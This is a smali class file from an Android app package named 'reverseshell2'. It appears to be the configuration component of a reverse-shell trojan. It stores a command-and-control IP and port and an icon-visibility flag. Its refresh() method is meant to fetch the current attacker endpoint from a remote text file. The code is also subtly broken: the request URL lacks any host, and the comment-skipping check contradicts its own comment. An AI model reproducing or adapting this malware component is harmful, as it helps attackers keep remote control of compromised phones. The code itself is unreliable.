.class public Lcom/example/reverseshell2/config;
.super Ljava/lang/Object;
.source "config.java"


# static fields
.field public static IP:Ljava/lang/String;

.field public static icon:Z

.field public static port:Ljava/lang/String;

.field static counter:I


# direct methods

# Fetch the current endpoint (host:port) from tunnel_config.txt in the
# project's public repository and store it in IP/port. Any failure (no
# network, comment/blank line, malformed data) keeps the current values,
# so the build-time endpoint always remains the fallback.
# The ?t=NNN cache-buster defeats CDN caching within a session.
.method public static refresh()V
    .locals 4

    sget v0, Lcom/example/reverseshell2/config;->counter:I

    add-int/lit8 v0, v0, 0x1

    sput v0, Lcom/example/reverseshell2/config;->counter:I

    invoke-static {v0}, Ljava/lang/Integer;->toString(I)Ljava/lang/String;
    move-result-object v0

    const-string v1, "?t="

    new-instance v2, Ljava/lang/StringBuilder;

    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V

    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    move-result-object v2

    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    move-result-object v2

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v2

    new-instance v0, Ljava/net/URL;

    invoke-direct {v0, v2}, Ljava/net/URL;-><init>(Ljava/lang/String;)V

    :try_start_0
    invoke-virtual {v0}, Ljava/net/URL;->openConnection()Ljava/net/URLConnection;
    move-result-object v0

    check-cast v0, Ljava/net/HttpURLConnection;

    const/16 v1, 0xbb8

    invoke-virtual {v0, v1}, Ljava/net/HttpURLConnection;->setConnectTimeout(I)V

    const/16 v1, 0x2710

    invoke-virtual {v0, v1}, Ljava/net/HttpURLConnection;->setReadTimeout(I)V

    const/4 v1, 0x1

    invoke-virtual {v0, v1}, Ljava/net/HttpURLConnection;->setDoInput(Z)V

    invoke-virtual {v0}, Ljava/net/HttpURLConnection;->getResponseCode()I
    move-result v1

    const/16 v3, 0xc8

    if-ne v1, v3, :cond_end

    invoke-virtual {v0}, Ljava/net/HttpURLConnection;->getInputStream()Ljava/io/InputStream;
    move-result-object v0

    new-instance v1, Ljava/io/InputStreamReader;

    invoke-direct {v1, v0}, Ljava/io/InputStreamReader;-><init>(Ljava/io/InputStream;)V

    new-instance v0, Ljava/io/BufferedReader;

    invoke-direct {v0, v1}, Ljava/io/BufferedReader;-><init>(Ljava/io/Reader;)V

    invoke-virtual {v0}, Ljava/io/BufferedReader;->readLine()Ljava/lang/String;
    move-result-object v3

    if-eqz v3, :cond_end

    const-string v2, "#"

    invoke-virtual {v3, v2}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z
    move-result v1

    if-nez v1, :second_line

    invoke-virtual {v0}, Ljava/io/BufferedReader;->readLine()Ljava/lang/String;
    move-result-object v3

    goto :have_line

    :second_line
    nop

    :have_line
    if-eqz v3, :cond_end

    invoke-virtual {v3}, Ljava/lang/String;->length()I
    move-result v1

    if-lez v1, :cond_end

    const/4 v1, 0x2

    const-string v2, ":"

    invoke-virtual {v3, v2, v1}, Ljava/lang/String;->split(Ljava/lang/String;I)[Ljava/lang/String;
    move-result-object v3

    array-length v1, v3

    const/4 v2, 0x2

    if-lt v1, v2, :cond_end

    const/4 v1, 0x0

    aget-object v2, v3, v1

    sput-object v2, Lcom/example/reverseshell2/config;->IP:Ljava/lang/String;

    const/4 v1, 0x1

    aget-object v2, v3, v1

    sput-object v2, Lcom/example/reverseshell2/config;->port:Ljava/lang/String;

    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    :cond_end
    return-void

    :catch_0
    return-void
.end method
.method static constructor <clinit>()V
    .locals 1

    .line 4
    const-string v0, "127.0.0.1"

    sput-object v0, Lcom/example/reverseshell2/config;->IP:Ljava/lang/String;

    .line 5
    const-string v0, "8080"

    sput-object v0, Lcom/example/reverseshell2/config;->port:Ljava/lang/String;

    .line 6
    const/4 v0, 0x1

    sput-boolean v0, Lcom/example/reverseshell2/config;->icon:Z

    return-void
.end method

.method public constructor <init>()V
    .locals 0

    .line 3
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method
